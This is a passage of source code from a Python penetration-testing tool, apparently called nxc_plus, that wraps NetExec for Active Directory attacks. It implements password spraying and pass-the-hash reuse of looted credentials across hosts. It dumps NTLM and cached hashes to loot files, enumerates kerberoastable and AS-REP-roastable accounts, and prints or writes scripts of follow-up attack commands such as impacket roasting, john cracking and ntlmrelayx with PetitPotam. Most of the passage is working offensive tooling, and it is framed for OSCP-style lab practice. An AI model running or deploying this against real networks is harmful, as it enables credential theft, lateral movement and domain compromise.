        self._start_heartbeat()
        try:
            target_workers = min(self.target_workers, len(self.targets))
            if target_workers <= 1:
                for target in self.targets:
                    if self._stop.is_set(): break
                    try:
                        r = self._scan_target(
                            target, preprobed.get(target) if preprobed else None)
                        with self._progress_lock:
                            self._scan_done += 1
                            self._done = self._total = 0
                            self._clear_progress()
                        print_target_block(r, self.extra_hash, self.verbose)
                        sys.stdout.flush()
                        with self._progress_lock:
                            if self._scan_done < self._scan_total:
                                self._redraw()
                        if self.creds_file and r.successes:
                            try: append_creds(self.creds_file, r)
                            except OSError as exc:
                                print_info("[!]", f"could not write creds file: {exc}")
                        results.append(r)
                    except KeyboardInterrupt:
                        raise
                    except Exception as exc:
                        r = self._failed_result(target, exc)
                        results.append(r)
            else:
                with self._progress_lock:
                    self._done = self._total = 0
                    self._scan_done = 0
                    self._scan_total = len(self.targets)
                    self._current_proto = f"with {target_workers} target workers"
                    self._redraw()

                with ThreadPoolExecutor(max_workers=target_workers) as pool:
                    future_to_target = {
                        pool.submit(self._scan_target, target,
                                    preprobed.get(target) if preprobed else None,
                                    False): target
                        for target in self.targets
                    }
                    for fut in as_completed(future_to_target):
                        if self._stop.is_set(): break
                        target = future_to_target[fut]
                        try:
                            r = fut.result()
                        except KeyboardInterrupt:
                            raise
                        except Exception as exc:
                            r = self._failed_result(target, exc)
                        with self._progress_lock:
                            self._scan_done += 1
                            self._clear_progress()
                        print_target_block(r, self.extra_hash, self.verbose)
                        sys.stdout.flush()
                        with self._progress_lock:
                            if self._scan_done < self._scan_total:
                                self._redraw()
                        if self.creds_file and r.successes:
                            try: append_creds(self.creds_file, r)
                            except OSError as exc:
                                print_info("[!]", f"could not write creds file: {exc}")
                        results.append(r)
        finally:
            self._stop_heartbeat()
            self._clear_progress()
            if len(results) > 1 and not self._stop.is_set():
                self._print_summary(results)
                self._print_probe_warning(results)
            if not self._stop.is_set():
                self._run_reuse(results)
                self._run_delegation(results)
            if self.json_out:    self._write_json(results)
            if self.script_file: self._write_script(results)
            if not self._stop.is_set():
                self._print_next_steps(results)
                self._notify_done(results)
        return 130 if self._stop.is_set() else 0

    def _failed_result(self, target: str, exc: Exception) -> TargetResult:
        self._clear_progress()
        print_info("[!]", f"error on {target}: {exc.__class__.__name__}: {exc}")
        if self.debug:
            import traceback; traceback.print_exc()
        else:
            print_info("[!]", "re-run with --debug for traceback")
        failed = TargetResult(target=target)
        failed.scanned = False
        failed.skipped_reason = f"error: {exc.__class__.__name__}"
        return failed

    def _print_probe_warning(self, results: list[TargetResult]) -> None:
        if self.no_port_probe:
            return
        skipped = [r for r in results if not r.scanned and r.skipped_reason == "no open ports"]
        if not skipped:
            return
        print_info("[!]", f"port probe skipped {len(skipped)}/{len(results)} targets with no open checked ports")
        if len(skipped) == len(results):
            first = skipped[0].real_ip or skipped[0].target
            dev, via = _route_to(first)
            tunnel = _is_pivot_dev(dev)
            print_info("[!]", "nothing answered on any port, on any target: nothing was tested")
            if dev and not tunnel:
                print_info("[!]", f"{first} routes out {dev}" + (f" via {via}" if via else "")
                           + " — not through a pivot tunnel")
                print_info("[*]", "if this is an internal subnet, bring the tunnel up first "
                                  "(ligolo: start the agent on the pivot box, then add the route), "
                                  "then check: ip route get " + first)
            elif tunnel:
                print_info("[!]", f"{first} routes through the pivot tunnel ({dev}), but no port answered: "
                                  "the tunnel is likely carrying no TCP")
                print_info("[*]", f"test it: nc -zv -w5 {first} 445   (ping is no test - ligolo answers "
                                  "ICMP from the agent even when TCP is dead)")
                print_info("[*]", "ligolo console: tunnel_stop, tunnel_start; still dead -> restart the agent "
                                  "on the pivot box, then nc again before re-running")
            else:
                print_info("[*]", f"route to {first} looks right ({dev}); hosts may be filtering the probe: "
                                  "retry with --no-port-probe")
        print()

    # ── banner ─────────────────────────────────────────────────────────
    def _print_banner(self) -> None:
        """The run's settings, shown with -v only: the user reads results, not
        worker counts. The log file is still created here, every time."""
        cl = f"{len(self.passwords)}p / {len(self.hashes)}h"
        print()
        if self.verbose:
            print_info("[*]", f"{CYAN}{BOLD}nxc3{RESET}  |  "
                              f"{len(self.targets)} targets  "
                              f"{len(self.users)} users  {cl}  {self.workers} workers")
            if not self.spray:
                print_info("[*]", f"target workers: {self.target_workers}")
            if self.spray:
                delay_str = f"{self.spray_delay}s delay" if self.spray_delay else "no delay"
                print_info("[*]", f"mode: SPRAY  ({delay_str} between rounds)")
        # nxc creates --log with open(path, "x") behind an exists-check. With
        # fifteen nxc starting together, two can pass the check and the second
        # dies with FileExistsError. Create the file first; they all append.
        try:
            if self.log_file and not os.path.isfile(self.log_file):
                with open(self.log_file, "a", encoding="utf-8") as fh:
                    fh.write(f"[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}]> nxc_plus run\n\n")
        except OSError:
            pass
        if self.verbose:
            print_info("[*]", f"nxc log: {self.log_file}")
            if self.creds_file:   print_info("[*]", f"creds output:  {self.creds_file}")
            if self.save_file:    print_info("[*]", f"saving output: {self.save_file}")
            if self.script_file:  print_info("[*]", f"script output: {self.script_file}")
            if self.kerberos:     print_info("[*]", "auth: kerberos cache")
            print()

    # ── summary ────────────────────────────────────────────────────────
    def _print_summary(self, results: list[TargetResult]) -> None:
        self._clear_progress()
        n_win = sum(1 for r in results if r.successes or r.anon_smb)
        # ── FIN banner — clear divider between scan output and the summary/next-steps ──
        bar = "━" * _SEP_W
        print("\n")
        print(f"{BOLD}{CYAN}{bar}{RESET}")
        print(f"{BOLD}{CYAN}  ■ FIN — END OF SCANS  │  SUMMARY & NEXT STEPS BELOW ▼{RESET}")
        print(f"{BOLD}{CYAN}{bar}{RESET}")
        print()
        print_info("[*]", f"scan complete  —  {n_win}/{len(results)} targets with credentials")
        scanned = [r for r in results if r.scanned]
        if not scanned:
            print()
            return
        _section("EXPOSURE", "per host: best access, and the services that gave it or could")
        # services worth naming when open: what an attacker would try next
        WATCH = {88: "Kerberos (DC)", 389: "LDAP", 1433: "MSSQL", 3306: "MySQL", 3307: "MySQL",
                 3389: "RDP", 5985: "WinRM", 5986: "WinRM/TLS", 22: "SSH", 21: "FTP",
                 2049: "NFS", 5900: "VNC", 80: "HTTP", 443: "HTTPS", 8080: "HTTP", 8443: "HTTPS"}
        rank = {"ADMIN": 3, "SHELL": 2, "valid": 1, "none": 0}
        for r in scanned:
            ip, host = r.real_ip or r.target, r.hostname or r.target
            best, how = "none", []
            for sc in r.successes:
                col, lbl = privilege_label(sc.is_guest, sc.is_admin, r.is_dc,
                                           sc.scope == "local", sc.protocol, sc.raw_message)
                up = lbl.upper()
                tier = ("ADMIN" if any(k in up for k in ("LOCAL ADMIN", "DOMAIN ADMIN", "SYSADMIN",
                                                         "ROOT ·", "ADMIN · ELEVATED")) else
                        "SHELL" if "SHELL" in up else "valid")
                if rank[tier] > rank[best]:
                    best = tier
                how.append(sc.protocol.upper())
            colour = {"ADMIN": RED + BOLD, "SHELL": MAGENTA + BOLD, "valid": GREEN, "none": DIM}[best]
            word = {"ADMIN": "ADMIN", "SHELL": "SHELL", "valid": "valid cred", "none": "no access"}[best]
            dc = f" {RED}{BOLD}[DC]{RESET}" if r.is_dc else ""
            via = f"  via {', '.join(dict.fromkeys(how))}" if how else ""
            print(f"  {BOLD}{host:<10}{RESET} {ip:<16} {colour}{word:<11}{RESET}{via}{dc}", flush=True)
            exposed = [f"{WATCH[p]} {p}" for p, _, _ in r.nmap_ports if p in WATCH]
            notes = []
            info = r.target_info or ""
            if "signing:False" in info: notes.append("SMB signing off (relay)")
            if "SMBv1:True" in info:    notes.append("SMBv1 on")
            if r.anon_smb:              notes.append("null session")
            if r.pivot_subnets:         notes.append("dual-homed → " + ", ".join(r.pivot_subnets))
            if exposed:
                print(f"  {'':<27} {DIM}open:{RESET} {', '.join(exposed)}", flush=True)
            if notes:
                print(f"  {'':<27} {YELLOW}! {'  · '.join(notes)}{RESET}", flush=True)
        print()

    # ── JSON output ────────────────────────────────────────────────────
    def _write_json(self, results: list[TargetResult]) -> None:
        def ser(s: Success) -> dict:
            return {"protocol":s.protocol,"scope":s.scope,"domain":s.domain,
                    "user":s.user,"secret":s.secret,"auth_type":s.auth_type.value,
                    "is_admin":s.is_admin,"is_guest":s.is_guest,"raw_message":s.raw_message}
        payload = {
            "scan_time":  datetime.now().isoformat(timespec="seconds"),
            "log_file":   self.log_file, "creds_file": self.creds_file,
            "kerberos":   self.kerberos, "protocols":  self.protocols,
            "spray_mode": self.spray,
            "targets": [{
                "target":r.target,"real_ip":r.real_ip,"hostname":r.hostname,
                "domain":r.domain,"is_dc":r.is_dc,"scanned":r.scanned,
                "skipped_reason":r.skipped_reason or None,
                "elapsed_seconds":round(r.elapsed,2),
                "open_protocols":r.open_protocols,"closed_protocols":r.closed_protocols,
                "anon_smb":r.anon_smb,"share_lines":r.share_lines,
                # Recon + loot: these were silently absent from the JSON export,
                # so a consumer parsing it got no ports and none of the loot.
                "nmap_ports":[{"port":p,"service":svc,"version":ver}
                              for p,svc,ver in r.nmap_ports],
                "cred_enum":[{"section":label,"lines":lines}
                             for label,lines in r.cred_enum],
                "domain_users":r.domain_users,
                "plaintext":r.plaintext,
                "loot_hashes":r.loot_hashes,
                "pivot_subnets":r.pivot_subnets,
                "successes":[ser(s) for s in r.successes],
                "guests":[ser(s) for s in r.guests],
            } for r in results],
        }
        try:
            with open(self.json_out,"w") as f: json.dump(payload,f,indent=2)
            print_info("[*]", f"JSON results: {self.json_out}")
        except OSError as exc:
            print_info("[!]", f"could not write JSON: {exc}")

    # ── shell script output ────────────────────────────────────────────
    def _write_script(self, results: list[TargetResult]) -> None:
        """Write a ready-to-run bash script with all suggested commands."""
        lines = [
            "#!/bin/bash",
            f"# nxc_plus — generated {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",
            "# Review carefully before running.",
            "# Remove the 'exit 0' at the bottom when ready.",
            "", "set -euo pipefail", "",
        ]
        for r in results:
            if not (r.successes or r.anon_smb or r.share_lines):
                continue
            ip   = r.real_ip or r.target
            host = r.hostname or ip
            dc   = "  [DC]" if r.is_dc else ""
            lines += [
                f"# {'─'*60}",
                f"# {host}  ({ip}){dc}",
                f"# {'─'*60}",
                "",
            ]
            if r.anon_smb:
                lines += [
                    "# ── anonymous SMB ─────────────────────────────",
                    f"smbclient -L //{ip} -N",
                    f"enum4linux-ng -A {ip}",
                    f"nxc smb {ip} -u '' -p '' --shares",
                    "",
                ]
            for s in sorted(r.successes, key=lambda x: (ALL_PROTOCOLS.index(x.protocol)
                            if x.protocol in ALL_PROTOCOLS else 99, int(x.local_auth))):
                if s.is_guest:
                    continue   # guest-only — anon block covers it
                scope = s.scope
                lines.append(f"# ── {s.protocol.upper()} / {scope} — {s.user} ──────────")
                try:
                    for label, cmd in build_suggestions(
                            s, ip=ip, hostname=r.hostname,
                            is_dc=r.is_dc, extra_hash=self.extra_hash):
                        lines += [f"# {label}", cmd, ""]
                except Exception:
                    pass
        lines += ["", "exit 0", ""]
        try:
            with open(self.script_file, "w") as f:
                f.write("\n".join(lines))
            os.chmod(self.script_file, 0o755)
            print_info("[*]", f"script written: {self.script_file}  (chmod +x applied)")
        except OSError as exc:
            print_info("[!]", f"could not write script: {exc}")

    # ── read-only AD enrichment (delegation / roastability) ────────────
    def _ldap_base(self, dc_ip: str, s: Success) -> list[str]:
        cmd = ["nxc", "ldap", dc_ip, "-u", s.user]
        if   s.auth_type == AuthType.KERBEROS: cmd.append("--use-kcache")
        elif s.auth_type == AuthType.HASH:     cmd.extend(["-H", s.secret])
        else:                                  cmd.extend(["-p", s.secret])
        cmd.extend(["--timeout", str(NETEXEC_TIMEOUT)])
        return cmd

    def _run_delegation(self, results: list[TargetResult]) -> None:
        """Read-only LDAP enrichment on a DC we have a valid domain cred for.
        Enumerate only — report findings and the attack commands; never exploit."""
        if self.quiet or not self.deleg or self._stop.is_set():
            return
        pick = None
        for r in results:
            if r.is_dc and r.real_ip:
                s = next((x for x in r.successes
                          if not x.local_auth and not x.is_guest), None)
                if s:
                    pick = (r, s); break
        if not pick:
            return
        r, s = pick
        dc_ip = r.real_ip
        base  = self._ldap_base(dc_ip, s)
        SPN   = "(&(samAccountType=805306368)(servicePrincipalName=*)(!(cn=krbtgt)))"
        ASREP = "(&(samAccountType=805306368)(userAccountControl:1.2.840.113556.1.4.803:=4194304))"
        checks = [
            ("kerberoastable (SPN) accounts", base + ["--query", SPN, "sAMAccountName"]),
            ("AS-REP roastable (no preauth)", base + ["--query", ASREP, "sAMAccountName"]),
            ("unconstrained delegation",      base + ["--trusted-for-delegation"]),
            ("all delegation rights",         base + ["--find-delegation"]),
            ("password-not-required accounts",base + ["--password-not-required"]),
            ("adminCount=1 (protected)",      base + ["--admin-count"]),
        ]
        print()
        print_info("[*]", f"AD enrichment — read-only LDAP checks on "
                          f"{r.hostname or dc_ip} as {s.user}  (--no-deleg to skip)")
        found = {}
        for label, cmd in checks:
            if self._stop.is_set():
                break
            stdout, _, timed = self._run_proc(cmd, SUBPROCESS_TIMEOUT)
            if timed:
                print_info("[-]", f"{label}: timed out", indent=1); continue
            # Same hardening as _cred_enum: never let an nxc traceback/error be
            # captured as "findings" (which would poison PRIME TARGETS / the
            # delegation next-steps) — and don't call a hard error "none found".
            hits = [h for h in self._parse_nxc_findings(stdout)
                    if not _is_nxc_noise(h)]
            # Every DC has unconstrained delegation by design — its own machine
            # account is NOT a finding. Drop it so we only flag NON-DC accounts
            # (the ones that are actually exploitable).
            if label == "unconstrained delegation" and r.hostname:
                dcacct = f"{r.hostname}$".lower()
                hits = [h for h in hits if h.split()[0].lower() != dcacct]
            found[label] = hits
            if hits:
                print_info("[+]", f"{label}  ({len(hits)}):", indent=1)
                for h in hits[:40]:
                    print(f"      {h}", flush=True)
            elif _nxc_errored(stdout):
                print_info("[-]", f"{label}: enumeration error (see raw nxc log)", indent=1)
            else:
                print_info("[*]", f"{label}: none found", indent=1)
        self._deleg_next_steps(found, dc_ip, r.domain or "domain.local", s)
        print()

    @staticmethod
    def _parse_nxc_findings(stdout: str) -> list[str]:
        """Strip nxc's 'PROTO  IP  PORT  HOST' prefix and status/banner lines,
        leaving only the actual query results (account names, MAQ value, etc.)."""
        hits = []
        for raw in _ANSI_RE.sub("", stdout).splitlines():
            line = raw.rstrip()
            if not line.strip():
                continue
            # Drop the nxc column prefix:  PROTO  IP  PORT  HOST  <content>
            m = re.match(r"^\s*\S+\s+\d+\.\d+\.\d+\.\d+\s+\d+\s+\S+\s+(.*)$", line)
            content = m.group(1).strip() if m else line.strip()
            if not content:
                continue
            # Skip nxc status markers and the OS/bind banner
            if content.startswith(("[*]", "[-]")):
                continue
            if "(name:" in content and "(domain:" in content:   # OS banner
                continue
            if content.startswith("[+]"):                       # bind-success echo
                continue
            hits.append(content)
        return hits

    def _deleg_next_steps(self, found: dict, dc_ip: str, domain: str, s: "Success") -> None:
        """Turn the enrichment findings into concrete follow-up commands, ordered
        by what actually gets you to DA on a typical (OSCP) domain: go after the
        privileged accounts first, roast second, and keep the advanced/exploit
        chains (noPac/RBCD/relay) clearly marked and last."""
        def has(label):
            return bool(found.get(label))
        # real credential filled in (no more USER:PASS placeholder)
        if s.is_hash:
            cred, chash = f"{domain}/{s.user}", f" -hashes :{s.secret}"
        else:
            cred, chash = f"{domain}/{s.user}:{s.secret}", ""

        primary, advanced = [], []

        # 1) PRIME TARGETS first — the actual goal
        if has("adminCount=1 (protected)"):
            BUILTIN = {"administrator", "krbtgt", "guest", "defaultaccount"}
            allnames = found["adminCount=1 (protected)"]
            targets  = [n for n in allnames if n.split()[0].lower() not in BUILTIN]
            if targets:
                primary.append((f"PRIME TARGETS — privileged non-default accounts: "
                                f"{', '.join(t.split()[0] for t in targets[:8])}",
                                "owning ANY one = likely domain compromise. Get their creds: "
                                "password-spray (no lockout here), cred reuse from looted hosts, "
                                "hunt SYSVOL/shares/descriptions, or dump a box one logged into"))
        # 2) roasting (realistic, offline, no lockout)
        if has("kerberoastable (SPN) accounts"):
            primary.append(("kerberoast the SPN accounts (crack offline, no lockout risk)",
                            f"impacket-GetUserSPNs -request -dc-ip {dc_ip} {cred}{chash} "
                            f"-outputfile kerb.hash  &&  john --format=krb5tgs kerb.hash --wordlist={WORDLIST}"))
        if has("AS-REP roastable (no preauth)"):
            primary.append(("AS-REP roast (no creds needed for the roast itself)",
                            f"impacket-GetNPUsers {domain}/ -dc-ip {dc_ip} -request -no-pass "
                            f"-usersfile users.txt  &&  john --format=krb5asrep asrep.hash --wordlist={WORDLIST}"))

        # 3) advanced — only REAL misconfigs, not defaults. MAQ=10 is the domain
        #    default (fires on every box) so it's pure noise and intentionally
        #    dropped. Unconstrained delegation on a NON-DC is a genuine finding.
        unc = found.get("unconstrained delegation") or []   # DC already filtered out upstream
        if unc:
            advanced.append(("unconstrained delegation on a NON-DC host — coerce a DC to auth "
                             f"to it, capture its TGT: {', '.join(u.split()[0] for u in unc[:5])}",
                             "impacket-ntlmrelayx + PetitPotam/printerbug  (exploit — run manually)"))

        if not primary and not advanced:
            return
        print()
        print_info("[*]", "enrichment — suggested next steps", indent=1)
        for why, cmd in primary:
            print(f"      {ORANGE}# {why}{RESET}", flush=True)
            print(f"      {cmd}", flush=True)
        if advanced:
            print(f"      {DIM}── advanced / exploit chains (verify, run by hand) ──{RESET}", flush=True)
            for why, cmd in advanced:
                print(f"      {DIM}# {why}{RESET}", flush=True)
                print(f"      {DIM}{cmd}{RESET}", flush=True)

    # ── next steps ─────────────────────────────────────────────────────
    def _reuse_cred_set(self, results) -> list[tuple]:
        """Unique (kind, user, secret, origin) from all loot — plaintext + PtH.
        Skips machine accounts and empty-password NT hashes."""
        seen, creds = set(), []
        for r in results:
            for pc in r.plaintext:
                if ":" not in pc:
                    continue
                u, p = pc.split(":", 1)
                if u.endswith("$") or not p:
                    continue
                k = ("pw", u.lower(), p)
                if k in seen:
                    continue
                seen.add(k); creds.append(("pw", u, p, r.real_ip or r.target))
            for h in r.loot_hashes:
                parts = h.split(":")
                if len(parts) < 4 or "$DCC2$" in h:
                    continue
                user, nt = (parts[0], parts[3]) if parts[1].isdigit() else (parts[0], parts[2])
                if user.endswith("$") or nt == "31d6cfe0d16ae931b73c59d7e0c089c0":
                    continue
                k = ("nt", user.lower(), nt)
                if k in seen:
                    continue
                seen.add(k); creds.append(("nt", user, nt, r.real_ip or r.target))
        return creds

    def _run_reuse(self, results: list[TargetResult]) -> None:
        """Spray every looted credential across every host — the pivot engine.
        Reports only genuinely NEW access (admin on a box we didn't own, or a
        foothold where we had none)."""
        if self.kerberos or self._stop.is_set():
            return
        creds = self._reuse_cred_set(results)
        if not creds:
            return
        ips = sorted({r.real_ip or r.target for r in results if (r.real_ip or r.target)})
        admin_ips = {r.real_ip for r in results if any(s.is_admin for s in r.successes)}
        valid_ips = {r.real_ip for r in results
                     if any(not s.is_guest for s in r.successes)}
        domain = next((r.domain for r in results if r.domain), "")
        print_info("[*]", f"reusing {len(creds)} looted credential(s) across "
                          f"{len(ips)} host(s) for NEW access")
        pivots, seen_report = [], set()
        self._start_heartbeat()
        for kind, user, secret, origin in creds:
            if self._stop.is_set():
                break
            with self._progress_lock:
                self._phase = f"reuse: {user}"
                self._redraw()
            # Blind --local-auth reuse tries a looted cred against every host's
            # local SAM; a miss is a failed attempt on that host's local account,
            # which can trip a *local* lockout. Skip it only when a real lockout
            # is pacing the run (never on OSCP links, where _lockout_active is
            # False, so the pivot engine is unchanged there). Domain reuse stays:
            # a valid domain cred authenticating doesn't raise badPwdCount.
            scopes = []
            if not self._lockout_active:
                scopes.append(["--local-auth"])
            if domain:
                scopes.append(["-d", domain])
            if not scopes:
                continue
            for scope in scopes:
                cmd = ["nxc", "smb", *ips, "-u", user]
                cmd += (["-H", secret] if kind == "nt" else ["-p", secret])
                cmd += scope + ["--timeout", str(NETEXEC_TIMEOUT)]
                try:
                    so, _, timed = self._run_proc(cmd, SUBPROCESS_TIMEOUT)
                except InterruptedError:
                    return
                if timed:
                    continue
                for raw in _ANSI_RE.sub("", so).splitlines():
                    marker, msg = parse_nxc_line(raw)
                    if marker != "[+]":
                        continue
                    hip = extract_ipv4(raw)
                    admin = "Pwn3d!" in raw
                    new = (admin and hip not in admin_ips) or \
                          (not admin and hip not in valid_ips)
                    if not new or (hip, admin) in seen_report:
                        continue
                    seen_report.add((hip, admin))
                    (admin_ips if admin else valid_ips).add(hip)
                    sc = "local" if "--local-auth" in scope else "domain"
                    tag = "Pwn3d!" if admin else "foothold"
                    print_info("[+]", f"NEW ACCESS  {hip}  {user} ({sc}) {tag}  "
                                      f"<- looted from {origin}", indent=1)
                    pivots.append((hip, user, sc, admin, origin))
        self._stop_heartbeat()
        self._reuse_pivots = pivots
        if not pivots:
            print_info("[*]", "no looted credential opened a new box "
                              "(the creds we hold don't pivot here)", indent=1)
        print()

    def _print_loot(self, results: list[TargetResult]) -> None:
        """LOOT + PIVOT sections: hash type IDed with the exact crack/use command,
        plaintext creds, and dual-homed pivot subnets."""
        ntlm  = sorted({h for r in results for h in r.loot_hashes
                        if ":::" in h})
        dcc2  = sorted({h for r in results for h in r.loot_hashes if "$DCC2$" in h})
        plain = sorted({p for r in results for p in r.plaintext})
        pivots = {}
        for r in results:
            for net in r.pivot_subnets:
                pivots.setdefault(net, r.real_ip or r.target)
        if not (ntlm or dcc2 or plain or pivots):
            return

        loot_dir = os.path.join(os.getcwd(), "nxc_plus-loot")
        def dump(name, data):
            if not data: return ""
            os.makedirs(loot_dir, exist_ok=True)
            path = os.path.join(loot_dir, name)
            try:
                open(path, "w").write("\n".join(data) + "\n"); return path
            except OSError: return ""

        print()
        print_info("[*]", "loot")
        if plain:
            print_info("[+]", f"PLAINTEXT ({len(plain)}) — use directly, no cracking:", indent=1)
            for p in plain[:8]:
                print_info("[+]", p, indent=2)
            dump("plaintext_creds.txt", plain)
        if ntlm:
            path = dump("ntlm_hashes.txt", ntlm)
            print_info("[*]", f"NTLM ({len(ntlm)}) -> pass-the-hash directly, or crack:", indent=1)
            print_info("[*]", f"john --format=NT {path} --wordlist={WORDLIST}"
                              f"   {DIM}(hashcat -m 1000){RESET}", indent=2)
        if dcc2:
            path = dump("dcc2.hash", dcc2)
            print_info("[*]", f"DCC2 cached ({len(dcc2)}) -> MUST crack:", indent=1)
            print_info("[*]", f"john --format=mscash2 {path} --wordlist={WORDLIST}"
                              f"   {DIM}(hashcat -m 2100){RESET}", indent=2)
        if pivots:
            print()
            print_info("[!]", "PIVOT SUBNETS — hidden networks via dual-homed hosts", indent=0)
            for net, via in sorted(pivots.items()):
                print_info("[!]", f"{net}  via {via}", indent=1)
                print_info("[*]", f"# tunnel through {via}, then: nxc_plus {net} -u <user> -p <pass>", indent=2)

    def _print_next_steps(self, results: list[TargetResult]) -> None:
        if self.quiet: return
        dcs: dict[str,list[tuple[str,str]]] = {}
        for r in results:
            if r.is_dc and r.real_ip:
                dcs.setdefault(r.domain or "<DOMAIN>", []).append(
                    (r.hostname or r.real_ip, r.real_ip))
        has_dcs   = bool(dcs)
        has_files = bool(self.save_file or self.creds_file or
                         self.json_out  or self.log_file or self.script_file)
        self._print_loot(results)
        if not has_dcs and not has_files: return

        # Only show the "next steps" header when there's real AD content — in
        # recon mode (no DC owned) the nmap per-port hints already cover it.
        if has_dcs:
            print_info("[*]", "next steps")
            print_info("[*]", "domain controllers", indent=1)
            for domain, hosts in dcs.items():
                for hostname, ip in hosts:
                    suffix = f"  ({domain})" if domain != "<DOMAIN>" else ""
                    print_info("[*]", f"{hostname}  {ip}{suffix}", indent=2)
            print()
            print_info("[*]", "no-auth AD attacks", indent=1)
            for domain, hosts in dcs.items():
                dc_ip = hosts[0][1]
                dom   = domain if domain != "<DOMAIN>" else "<DOMAIN>"
                print_info("[*]", f"# enumerate users", indent=2)
                print_info("[*]",
                    f"kerbrute userenum --dc {dc_ip} -d {dom} "
                    f"/usr/share/seclists/Usernames/Names/names.txt", indent=2)
                print_info("[*]", "# AS-REP roast (no creds needed)", indent=2)
                print_info("[*]",
                    f"impacket-GetNPUsers {dom}/ -dc-ip {dc_ip} "
                    f"-request -no-pass -usersfile users.txt", indent=2)
            print()
            print_info("[*]", "cracking hashes  (john = CPU, works without a GPU)", indent=1)
            print_info("[*]", f"john --format=krb5asrep asrep.hash --wordlist={WORDLIST}  # AS-REP  (hashcat -m 18200)", indent=2)
            print_info("[*]", f"john --format=krb5tgs   kerb.hash  --wordlist={WORDLIST}  # Kerberoast  (hashcat -m 13100)", indent=2)
            print_info("[*]", f"john --format=NT        ntds.hash  --wordlist={WORDLIST}  # NTLM  (hashcat -m 1000)", indent=2)

        # Colour key, always, ordered by how much access you have. Hotter = more.
        print()
        print(f"  {DIM}access, low to high:{RESET}  "
              f"{GREEN}valid user{RESET} cred works, no shell  {DIM}→{RESET}  "
              f"{MAGENTA}{BOLD}SHELL{RESET} you are on the box, escalate  {DIM}→{RESET}  "
              f"{RED}{BOLD}ADMIN{RESET} you own it", flush=True)
        print(f"  {DIM}Pwn3d! is nxc's own flag: admin on smb/wmi/mssql, only a login on winrm/rdp/ssh.   "
              f"{RESET}{ORANGE}# orange{RESET}{DIM} = run this   {RESET}{YELLOW}yellow{RESET}{DIM} = unconfirmed, check it{RESET}", flush=True)
        if has_files:
            print(flush=True)
            print_info("[*]", "output files", indent=1)
            if self.save_file:   print_info("[*]", f"formatted output  ->  {self.save_file}",   indent=2)
            if self.creds_file:  print_info("[*]", f"valid creds (TSV) ->  {self.creds_file}",  indent=2)
            if self.json_out:    print_info("[*]", f"json results      ->  {self.json_out}",     indent=2)
            if self.script_file: print_info("[*]", f"shell script      ->  {self.script_file}",  indent=2)
            if self.log_file:    print_info("[*]", f"nxc raw log       ->  {self.log_file}",     indent=2)
        print()


# ─── CLI ───────────────────────────────────────────────────────────────
def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        prog="nxc_plus",
        description=(
            f"{BOLD}nxc3{RESET} — all-in-one recon: nmap service scan + "
            f"NetExec (nxc) across every protocol\n"
            f"Point it at a target (with or without creds). Discovers hosts, scans "
            f"ports/services, tests creds where given, and surfaces next-step commands. "
            f"Enumeration only — never exploits. (fork of Marksploit)"
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=f"""
{BOLD}EXAMPLES{RESET}

  Basic spray against a single host:
    nxc3 -t 192.168.1.10 -u admin -p 'Password123'

  CIDR range, multiple users and passwords:
    nxc3 -t 192.168.1.0/24 -u users.txt -p passwords.txt

  Pass-the-Hash:
    nxc3 -t 192.168.1.10 -u admin -H aad3b435...:31d6cfe0...

  Kerberos ticket cache:
    nxc3 -t dc01.corp.local -u admin -k

  Specific protocols only:
    nxc3 -t 192.168.1.10 -u admin -p pw --protocols smb,winrm,rdp

  {BOLD}Lockout-safe spray across subnet (recommended for AD){RESET}:
    nxc3 -t 192.168.1.0/24 -u users.txt -p passwords.txt \\
               --spray --spray-delay 30

  Full output suite (credentialed enum runs automatically):
    nxc3 -t targets.txt -u users.txt -p passwords.txt \\
               --spray --spray-delay 60 \\
               --creds-file creds.tsv --script cmds.sh -S output.txt

{BOLD}SPRAY vs NORMAL MODE{RESET}

  Normal:  for each target -> test all creds   (fast, lockout risk on AD)
  Spray:   for each cred   -> test all targets  (lockout-safe, recommended for AD)

  Use --spray-delay 30 to match a standard 30-minute observation window.
  A delay of 0 means no pause — only safe on non-AD or permissive lockout policy.
"""
    )

    tgt = p.add_argument_group("TARGET")
    tgt.add_argument("-t", "--target", required=True,
        metavar="TARGET",
        help="IP, hostname, CIDR, range (1.2.3.4-6), comma-separated, or file.")

    cred = p.add_argument_group("CREDENTIALS (optional — omit for pure recon)")
    cred.add_argument("-u", "--user", required=False,
        metavar="USER",
        help="Username or file of usernames. Omit for unauthenticated recon only.")
    cred.add_argument("-p", "--password",
        metavar="PASS",
        help="Password or file of passwords.")
    cred.add_argument("-U", "--user-file", metavar="FILE",
        help="File of usernames, one per line (same as giving -u a file, but never read as a literal name).")
    cred.add_argument("-P", "--pass-file", metavar="FILE",
        help="File of passwords, one per line (same as giving -p a file).")
    cred.add_argument("-H", "--hash",
        metavar="HASH",
        help="NTLM hash (LM:NT or NT-only). File of hashes also accepted.")
    cred.add_argument("-d", "--domain",
        metavar="DOMAIN",
        help="Domain to authenticate against (passed to nxc as -d). "
             "Omit to let nxc auto-detect from the target.")
    cred.add_argument("-k", "--kerberos", action="store_true",
        help="Use Kerberos ticket cache ($KRB5CCNAME). Cannot mix with -p/-H.")

    proto = p.add_argument_group("PROTOCOLS")
    proto.add_argument("--protocols", metavar="LIST",
        help=f"Comma-separated subset to test. "
             f"Default: all. Valid: {','.join(ALL_PROTOCOLS)}")
    proto.add_argument("--no-port-probe", action="store_true",
        help="Skip TCP port probe — test all selected protocols regardless.")
    proto.add_argument("--max-cidr-hosts", type=int, default=DEFAULT_MAX_CIDR_HOSTS,
        metavar="N",
        help=f"Max hosts to expand from a CIDR. Default: {DEFAULT_MAX_CIDR_HOSTS}.")
    proto.add_argument("--timeout-skip", action="store_true",
        help="If a host times out on one protocol, skip remaining protocols "
             "for that host immediately rather than waiting them out.")

    spray = p.add_argument_group("SPRAY MODE  (lockout-safe AD spraying)")
    spray.add_argument("--spray", action="store_true",
        help="Enable spray mode: iterate credentials-first across all targets. "
             "One attempt per account per round — safe against lockout policies.")
    spray.add_argument("--spray-delay", type=int, default=DEFAULT_SPRAY_DELAY,
        metavar="SECONDS",
        help=f"Seconds to wait between spray rounds. Default: {DEFAULT_SPRAY_DELAY}. "
             "Set 0 for no delay (only safe on non-AD or permissive policy).")
    spray.add_argument("--no-ad", action="store_true",
        help="No lockout risk (standalone / local-auth boxes): skip the lockout "
             "pre-flight and run full-speed parallel. Default reads the domain "
